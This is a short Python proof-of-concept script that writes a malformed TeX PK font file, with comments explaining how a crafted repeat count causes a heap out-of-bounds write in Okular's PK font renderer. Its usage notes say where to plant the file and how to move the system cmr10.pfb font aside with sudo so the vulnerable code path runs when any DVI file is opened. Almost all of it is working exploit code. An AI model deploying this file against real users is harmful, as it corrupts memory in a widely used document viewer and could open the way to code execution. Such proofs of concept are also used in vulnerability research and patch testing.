#!/usr/bin/env python3
"""


Usage:
    python3 okular_pk_poc.py

    Then place malicious.pk at:
    ~/texmf/fonts/pk/lexmarks/public/cm/dpi1200/cmr10.1200pk

    Remove cmr10.pfb to force PK path:
    sudo mv /usr/share/texlive/texmf-dist/fonts/type1/public/amsfonts/cm/cmr10.pfb /tmp/

    Open any DVI file in a vulnerable Okular build.
"""

import struct

def one(v): return struct.pack('B', v & 0xFF)
def four(v): return struct.pack('>I', v & 0xFFFFFFFF)

pk = b''
pk += one(247)        # PK_PRE
pk += one(89)         # PK_ID
pk += one(0)          # comment length = 0
pk += four(0)         # design size
pk += four(0)         # checksum
pk += four(0x10000)   # hppp
pk += four(0x10000)   # vppp

# flag_byte=0xD0: PK_dyn_f=13, paint_switch=0, flag_low_bits=0 (n=1)
#
# raster nibble sequence: E,0,0,0,0,1,0,0,0,0,8,0,8,8
#   nibble E(14) -> i==14 -> PK_repeat_count = PK_packed_num()
#   0,0,0,0,1,0,0,0,0 -> long form -> PK_repeat_count = 65534
#   nibble 8 -> count = 8 >= h_bit(8) -> OOB write loop triggered:
#     for (i = 65534 * 4 / 4; i > 0; --i) { *cp++ = ... }
#   65534 writes past 8-byte buffer -> heap corruption
raster = bytes([0xE0, 0x00, 0x01, 0x00, 0x00, 0x80, 0x88])

glyph_data  = b'\x00\x00\x00'  # fpwidth (3 bytes, n=1)
glyph_data += one(0)            # vertical escapement
glyph_data += one(8)            # w = 8 pixels
glyph_data += one(2)            # h = 2 rows -> buffer = 8 bytes
glyph_data += one(0)            # x offset
glyph_data += one(0)            # y offset
glyph_data += raster

bytes_left = len(glyph_data)
glyph = one(0xD0) + one(bytes_left) + one(65) + glyph_data  # ch=65 ('A')
pk += glyph
pk += one(140)  # PK_POST

with open('malicious.pk', 'wb') as f:
    f.write(pk)

print(f'Created malicious.pk ({len(pk)} bytes)')
print(f'PK_repeat_count = 65534, buffer = 8 bytes -> OOB write')
